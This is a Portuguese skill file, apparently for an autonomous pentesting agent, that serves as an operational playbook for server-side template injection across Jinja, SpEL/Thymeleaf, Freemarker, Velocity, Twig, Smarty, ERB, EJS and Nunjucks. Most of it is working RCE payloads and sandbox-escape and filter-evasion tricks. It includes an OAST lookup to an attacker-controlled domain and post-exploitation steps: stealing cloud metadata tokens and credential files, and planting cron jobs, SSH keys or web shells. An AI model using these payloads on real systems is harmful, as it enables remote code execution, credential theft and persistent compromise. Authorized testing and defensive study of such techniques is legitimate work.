---
name: ssti
description: Injeção de template server-side em Jinja / Mako / Velocity / Freemarker / Thymeleaf / Twig / Handlebars / EJS / ERB com fingerprint de engine, escape de sandbox e cadeias de gadgets para RCE
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/ssti.md
---

# Server-Side Template Injection

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Injeção de template server-side em Jinja / Mako / Velocity / Freemarker / Thymeleaf / Twig / Handlebars / EJS / ERB com fingerprint de engine, escape de sandbox e cadeias de gadgets para RCE

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
SSTI acontece quando o input do usuário chega a um template engine como sintaxe em vez de dado - `{{user_input}}` renderizado pelo Jinja, `${user_input}` pelo Velocity / SpEL, `<%= user_input %>` pelo ERB / EJS. O impacto final é quase sempre RCE, porque template engines são feitas para avaliar expressões e a maioria vaza acesso ao runtime da linguagem hospedeira (builtins do Python, reflection do Java, prototypes do JavaScript). O custo de descoberta é baixo - uma sonda `{{7*7}}` - mas a cadeia de gadgets até RCE muda bastante por engine, então o fingerprint de engine é o passo que sustenta o resto.

### Superfície de ataque

**Formatos de input que chegam ao renderer**
- Campos de formulário, valores de query / path / header, cookies, variáveis JSON / GraphQL
- Nomes de arquivo e metadados processados por templates de documento / relatório
- Campos de assunto / corpo / seletor de template em e-mail
- Endpoints de tema / customização (geração de CSS / HTML, widgets de dashboard, templates de payload de webhook)
- Conteúdo Markdown / WYSIWYG renderizado por uma camada de template downstream

**Padrões de código que habilitam injeção**
- Input do usuário concatenado numa string de template antes de `render(template_str)` em vez de passado como variável de contexto para `render(template_obj, context)`
- Recursos de "editor de template" para tenants / admins, onde o *próprio template* é controlável pelo usuário
- Cadeias `format()` / `sprintf()` / estilo printf com format string controlada pelo usuário downstream de um template
- Valores YAML / TOML / JSON cujas strings são avaliadas depois por um template

**Engines no escopo**
- Python: Jinja2, Mako, Django (limitado)
- Java: Velocity, Freemarker, Thymeleaf (com SpEL), JSP EL
- JS / Node: Handlebars, Nunjucks, EJS, Pug, Marko, Dust
- Ruby: ERB, Haml, Slim
- PHP: Twig, Smarty, Blade
- .NET: Razor, RazorEngine

### Alvos de alto valor

- Pipelines de render de e-mail (templates de assunto / corpo / "from")
- Geradores de PDF / relatório (render server-side → browser headless)
- Editores de tema e de plugin de CMS
- Templates de payload de webhook e de notificação
- Formatadores de resposta de API que interpolam strings (rótulos de paginação, mensagens de erro, renders de campo customizado)
- Editores de template de admin / tenant - recursos explícitos de "edite seu template"

### Reconhecimento

#### Pontos de injeção

- Envie uma string benigna e grep as respostas (HTML, JSON, e-mails, PDFs) por reflexão verbatim
- Qualquer lugar onde o input do usuário cai num valor claramente templatizado (painéis de preview, painéis "sua mensagem vai ficar assim…") é sinal alto
- Verifique páginas de erro - muitas engines vazam sintaxe de template em stack traces

#### Fingerprint de engine

A sonda diferencial clássica - a maioria das engines avalia exatamente um destes, se identificando:

| Sonda | Renderiza para | Família de engine |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks |
| `{{7*'7'}}` | `7777777` (Jinja) ou `49` (Twig) | distingue Jinja de Twig |
| `${7*7}` | `49` | Velocity / Freemarker / SpEL / JSP EL / Thymeleaf |
| `<%= 7*7 %>` | `49` | ERB / EJS |
| `#{7*7}` | `49` | Pug / alguns contextos Ruby |
| `{{= 7*7 }}` | `49` | doT.js |

Para o Thymeleaf especificamente, a forma de selection-expression `*{...}` também avalia, mas só dentro de um escopo `th:object`; `${...}` é a sonda universal.

Sinais secundários: texto da mensagem de erro (nome da engine no stack trace), diferencial de sintaxe de comentário (`{# #}` Jinja vs `<%# %>` ERB vs `{* *}` Smarty), sintaxe de filtro (`|` vs `:` vs espaço).

#### Sondas cegas

Quando a saída não é refletida:

- **Time-based**: payload que dispara um sleep na linguagem hospedeira (`{{''.__class__.__mro__[1].__subclasses__()[<idx>](...)}}` para Jinja, `${T(java.lang.Thread).sleep(5000)}` para SpEL, `<%= sleep(5) %>` para ERB)
- **OAST**: payload que faz um lookup DNS ou fetch HTTP para infraestrutura do atacante (`{{request.application.__globals__.__builtins__.__import__('socket').gethostbyname('x.attacker.tld')}}`)
- **Diff de length / ETag**: payload cuja avaliação muda o tamanho do corpo, mesmo que o valor não seja visível diretamente

### Vulnerabilidades-chave

#### Jinja2 / Mako (Python)

A caminhada clássica por classes do Python - todo objeto expõe sua method-resolution-order, que leva a `object`, que expõe toda subclasse carregada no interpretador, o que inclui coisas como `subprocess.Popen`:

```jinja
{{''.__class__.__mro__[1].__subclasses__()}}
```

Localize uma subclasse útil e chame. Gadgets comuns quando builtins são alcançáveis via globals:

```jinja
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

Sandbox bypass: mesmo com `SandboxedEnvironment`, truques de attribute-lookup (`|attr('__class__')`) e acesso a `request.environ` podem reintroduzir alcançabilidade. Verifique se a aplicação expõe `request`, `config`, `cycler` ou qualquer global do framework no contexto do template.

#### Velocity / Freemarker / Thymeleaf (Java)

SpEL (Spring Expression Language) - usada pelo Thymeleaf e por vários componentes Spring - alcança `Runtime` pelo operador de tipo `T()`. Note que `Runtime.exec()` retorna um objeto `java.lang.Process` cujo `toString()` é `"Process[pid=...]"`, **não** o stdout do comando. Para obter saída refletida você precisa consumir o `InputStream` do processo:

```spel
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

A primeira forma confirma a execução (o objeto Process renderizado prova que a chamada rodou); a forma com Scanner está disponível universalmente; a forma com `IOUtils` é mais curta quando o Apache Commons IO está no classpath. Em contextos cegos, valide via OAST ou sleep.

O `freemarker.template.utility.Execute` é o gadget canônico de RCE no Freemarker quando não está em denylist e, ao contrário do `Runtime.exec`, devolve a saída do comando como string diretamente:

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

Gadgets de Velocity normalmente não têm `$Runtime` no contexto - isso não é built-in padrão do Velocity. A abordagem portável é reflection na classe string a partir de qualquer objeto alcançável:

```velocity
#set($s = "")
#set($r = $s.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null))
$r.exec("id")
```

Isso exige o `UberspectImpl` default (Velocity 1.x e Velocity 2.x sem `SecureUberspector`); vale a mesma ressalva do `Process.toString()` - capture o stdout via `Scanner` ou `BufferedReader` se precisar de saída refletida. Se a aplicação usa Velocity Tools, `$class` (um `ClassTool`) costuma estar no escopo e encurta bastante a cadeia.

SSTI em Thymeleaf exige controle sobre a *fonte do template*, não só sobre uma variável de modelo ligada ao template - o binding normal do Spring MVC renderiza `${userInput}` como valor, nunca reavaliado como SpEL. A superfície explorável é `templateEngine.process(userControlledString, ctx)`, templates de e-mail / notificação editáveis por admin e fragmentos de template compostos a partir de input do usuário. Quando essa superfície existe, os mesmos payloads SpEL se aplicam:

```html
<div th:utext="${T(java.lang.Runtime).getRuntime().exec('id')}"></div>
<div th:utext="${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}"></div>
```

Confundir isso com binding normal de modelo gera falso positivo - confirme que a fonte do template em si é influenciada pelo atacante antes de reportar.

#### Smarty / Twig / Blade (PHP)

Bypasses do sandbox do Twig são específicos de versão. O gadget histórico canônico (Twig 1.x) registrava `system` como callback de filtro indefinido e depois invocava via pipeline de filtros:

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

Isso foi corrigido - no Twig 2.x / 3.x `_self` devolve o nome do template como string e não expõe mais `.env`. Bypasses modernos dependem de quais extensões estão carregadas e da política de sandbox ativa; consulte os avisos de segurança publicados do Twig para o estado atual e sonde com os gadgets da versão (abuso de filtro/função, reflection em `_context` em algumas configs).

O `{php}...{/php}` do Smarty foi a primitiva histórica de RCE; depreciado no Smarty 3 e removido no 4. No Smarty moderno, a superfície é invocação de método estático e reflection do objeto de template - `{$smarty.template_object->smarty->...}` volta até a engine do Smarty, e chamadas estáticas diretas em classes na whitelist (ex.: `{Smarty_Internal_Write_File::writeFile(...)}` em instalações mal configuradas) alcançam o filesystem. Sonde as duas antes de assumir que o Smarty está endurecido.

Blade (Laravel) compila templates para PHP no primeiro render e faz cache da saída compilada, então os caminhos perigosos são de runtime: `Blade::render($userControlledString, ...)`, `Blade::compileString(...)` com input do usuário, ou qualquer bloco `@php ... @endphp` alcançável cujo corpo é composto a partir de input do usuário - os três são RCE direta.

#### ERB / Haml (Ruby)

Avaliação direta de Ruby - backticks são o caminho mais curto que *reflete* a saída do comando:

```erb
<%= `id` %>
<%= IO.popen('id').read %>
<% require 'open3'; out, _ = Open3.capture2('id'); %><%= out %>
<%= system('id') %>
```

As três primeiras formas renderizam o stdout do comando na resposta. `system('id')` retorna `true`/`false` e imprime a saída do comando no stdout do *servidor*, não no corpo HTTP - útil para confirmar que a execução funcionou, não para capturar saída. Combine com OAST ou um efeito colateral (file write, lookup DNS) quando a resposta não reflete nada.

Haml é a mesma superfície de risco em sintaxe diferente. `instance_eval` / `class_eval` encadeados a partir de qualquer objeto alcançável viram RCE.

#### Handlebars / Nunjucks / EJS (JavaScript)

EJS avalia JavaScript inline:

```ejs
<%= require('child_process').execSync('id').toString() %>
```

Nunjucks via caminhada de constructor em objetos alcançáveis:

```nunjucks
{{range.constructor("return require('child_process').execSync('id')")()}}
```

O Handlebars em si é mais difícil (helpers default são restritos), mas helpers customizados que passam argumentos para `eval`, `Function` ou `child_process` reabrem a superfície. Sonde também prototype pollution como amplificador de SSTI - uma vez que `Object.prototype` está poluído, a lógica de template downstream pode executar caminhos de código controlados pelo atacante.

### Técnicas de bypass

**Escape de sandbox - padrões genéricos**
- **Attribute lookup em vez de acesso direto**: `{{x.__class__}}` bloqueado? tente `{{x|attr('__class__')}}`
- **Class walk para recuperar builtins removidos**: `{{[].__class__.__base__.__subclasses__()}}` enumera tudo o que está carregado
- **Jogos com constructor de string**: `'__import__'.__class__` etc., quando o literal `__import__` é filtrado
- **Aliasing de filtro / função**: o mesmo callable alcançável por nomes diferentes - ache um que não esteja na denylist
- **Conversão implícita**: objeto cujo `__str__` / `toString` dispara código, forçado por concatenação

**Evasão de filtro e parser**
- Variantes de espaço / caixa em palavras-chave: `{{7 *7}}`, `{{ 7*7 }}`, `{{7*7}}`
- Concatenação de string para montar identificadores em denylist: `{{('__cl'+'ass__')}}`, `{{request|attr('__cl'~'ass__')}}` - divide um token sem comentário (o lexer do Jinja não reconhece `{#` em modo de expressão, então o token splitting estilo SQL `/**/` não funciona aqui)
- Camadas de encoding: o payload chega URL-encoded, passa por JSON decode e depois é renderizado pelo template - escolha o encoding que sobrevive ao filtro mas é decodificado antes do render
- Jogos de precedência de operador: `((7)*(7))`, `7**7`, `7+0+7`
- Truncamento por null byte: `{{x%00.evil}}` - encerra o payload para alguns filtros pré-template, mas não para o parser do template
- Normalização Unicode: smart quotes, dígitos fullwidth - contornam denylists ingênuas e normalizam de volta no render

**Polyglot e avaliação encadeada**
- Pipelines multi-engine: a saída da engine A alimenta a engine B - monte payload válido nas duas, ou escape de A e injete para B
- Markdown / RST embutido num template - o parser de Markdown pode remover seu payload, mas um bloco de código sobrevive e chega ao template
- Format string → template: formato estilo printf aplicado antes do render do template; payload inerte como format string mas vivo como template

### Primitivas de RCE

**Execução direta de comando por linguagem**
- Python: `os.system`, `os.popen`, `subprocess.run`, `subprocess.Popen`, `__import__('os').system`
- Java: `Runtime.getRuntime().exec`, `ProcessBuilder`, `freemarker.template.utility.Execute`
- Ruby: backticks, `system`, `exec`, `Open3.capture2`, `IO.popen`, `%x{}`
- JavaScript / Node: `require('child_process').execSync` / `exec` / `spawn`; `require.main.require(...)` quando é preciso carregar módulo aninhado (`process.mainModule` é a forma antiga, depreciada desde o Node 14 mas ainda presente na maioria dos contextos CJS)
- PHP: `system`, `passthru`, `exec`, `shell_exec`, backticks, `popen`

**Indireto / segundo estágio**
- File write no webroot → disparo via request HTTP subsequente (quando exec de shell está bloqueado mas file write não)
- Defina uma função / macro inline que roda no próximo render
- Gadget de desserialização insegura invocado pelo template (Java `ObjectInputStream`, Python `pickle`, PHP `unserialize`)
- Exfiltração DNS / HTTP quando o exec de shell não produz saída observável

### Pós-exploração

- Dump de ambiente (`env`, `os.environ`, `System.getenv`) - credenciais, tokens de metadata de cloud, URLs internas
- Fetch de metadata de cloud (`http://169.254.169.254/latest/meta-data/`, `http://metadata.google.internal/`) - tokens IAM
- Ler secrets do filesystem (`.env`, `.aws/credentials`, `~/.ssh/`, `/proc/self/environ`)
- Lateral via HTTP interno - endpoints de service mesh alcançáveis a partir do host que renderiza
- Persistência: cron, scheduled task, unit systemd, `~/.ssh/authorized_keys`, web shell no webroot

### Metodologia de teste

1. **Ache input templatizado** - qualquer lugar onde o servidor claramente templatiza input do usuário (painéis de preview, previews de e-mail, dashboards dinâmicos, campos customizados)
2. **Faça o fingerprint da engine** - rode a tabela de sondas diferenciais; confirme com uma segunda sonda
3. **Confirme avaliação, não reflexão** - `{{7*7}}` renderizando `49` (e não `{{7*7}}` literal) é a linha entre XSS e SSTI
4. **Sonde o estado do sandbox** - tente `{{self}}`, `{{config}}`, `{{request}}`, `{{cycler}}` (Jinja); `${self}`, `${T(java.lang.Class)}` (Java); `<%= self %>` (Ruby) - globals alcançáveis são o pool de gadgets
5. **Enumere gadgets** - class walk para Python / Node, reflection para Java, cadeia `require` para Node
6. **Chegue a RCE** - escolha a cadeia de gadgets mais curta até uma primitiva equivalente a shell
7. **Valide efeitos colaterais** - callback DNS, file write, sleep - qualquer coisa observável que prove execução

### Validação

1. Mostre saída avaliada para duas expressões distintas (`{{7*7}}` → `49` e `{{7*8}}` → `56`) para descartar coincidência ou reflexão hard-coded
2. Demonstre acesso a objeto (`{{self.__class__}}`, `${T(java.lang.Class)}`) confirmando reflection em runtime
3. Demonstre efeito colateral - lookup DNS para domínio controlado pelo atacante, sleep com delta mensurável, arquivo escrito em caminho conhecido
4. Para RCE: saída de comando capturada na resposta, arquivo escrito ou callback OAST contendo saída de comando
5. Entregue payload mínimo - a expressão mais simples que chega a RCE, não o polyglot de cozinha completa

### Falsos positivos

- Sintaxe de template refletida literalmente (`{{7*7}}` renderizado como `{{7*7}}`) - isso é forma de XSS, não SSTI
- Ambientes com sandbox onde a reflection funciona mas os objetos alcançáveis não expõem nada útil (Jinja `SandboxedEnvironment` sem `request` / `config` no contexto)
- Template engines client-side (Vue, Angular, Mustache rodando no browser) - isso é injeção de template client-side, impacto diferente (XSS, não RCE)
- Geradores Markdown / static-site que templatizam só no build, sem input do usuário chegando ao build
- Engines em que a saída é HTML-escapada antes de exibir, mascarando a avaliação como reflexão tipo XSS - verifique com uma sonda não-HTML (`{{7*7}}` numérico)

### Impacto

- Execução remota de código no host que renderiza (o desfecho padrão - quase toda engine vaza um caminho até ela)
- Exfiltração de dados server-side via cadeias de gadgets (filesystem, env vars, HTTP interno)
- Roubo de credencial de cloud via acesso ao serviço de metadata a partir do host comprometido
- Movimento lateral para serviços internos alcançáveis a partir do renderer
- Backdoor persistente via web shell ou plantio de chave de service account
- Comprometimento de build / supply chain quando o conteúdo templatizado é um artefato de build

### Dicas de operador

1. Sempre confirme com uma segunda sonda matemática (`{{7*8}}`) antes de comemorar - reflexão isolada de `49` pode ser coincidência
2. Fingerprint de engine primeiro, cadeia de gadgets depois - payload de engine errada é request desperdiçada e ruído no log do WAF
3. Para Jinja, o global alcançável de maior rendimento varia por framework (`request` no Flask, `config` sempre presente, `cycler` em Jinja antigo); pulverize os três antes de caminhar subclasses
4. SpEL está em todo lugar em stacks Spring - Thymeleaf, expression language do Spring Security, rotas do Spring Cloud Gateway; o mesmo formato de payload (`${T(java.lang.Runtime)...}`) funciona em todos eles
5. EJS / Nunjucks são comuns em apps Express / Koa - `require('child_process').execSync('id')` se `require` está no escopo (EJS), ou escape via `range.constructor("return require('child_process')...")()` para Nunjucks; `process.mainModule.require(...)` é a forma antiga, depreciada desde o Node 14
6. Escapes de sandbox normalmente estão a uma indireção de distância - lookup por `attr`, traversal de constructor, caminhada de MRO; a maioria dos ambientes "com sandbox" ainda alcança o runtime se você for por attribute access em vez de referência direta
7. Saída não refletida? Time-based e OAST funcionam tão bem quanto para SQLi - `${T(java.lang.Thread).sleep(5000)}` para SpEL, `{{cycler.__init__.__globals__.__import__('time').sleep(5)}}` (ou a caminhada `request.application.__globals__.__builtins__` no Flask) para Jinja - `__import__` puro não está no namespace do template e vai levantar `UndefinedError`
8. Previews de e-mail e geradores de PDF são minas de ouro - muitas vezes são construídos na mesma engine do site público, mas expostos a fluxos de input menos validados

### Resumo

SSTI é fundamentalmente diferente de XSS no mesmo ponto sintático: o payload roda no servidor, na linguagem hospedeira, com quaisquer objetos que a engine exponha. O fingerprint de engine pela tabela de sondas matemáticas estreita o espaço de busca imediatamente. Daí é uma corrida entre a denylist do sandbox e a capacidade de reflexão da linguagem - e a linguagem geralmente ganha. Trate qualquer input do usuário que chega a um renderer de template (não a uma variável de contexto templatizada) como forma de RCE até prova de sandbox.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
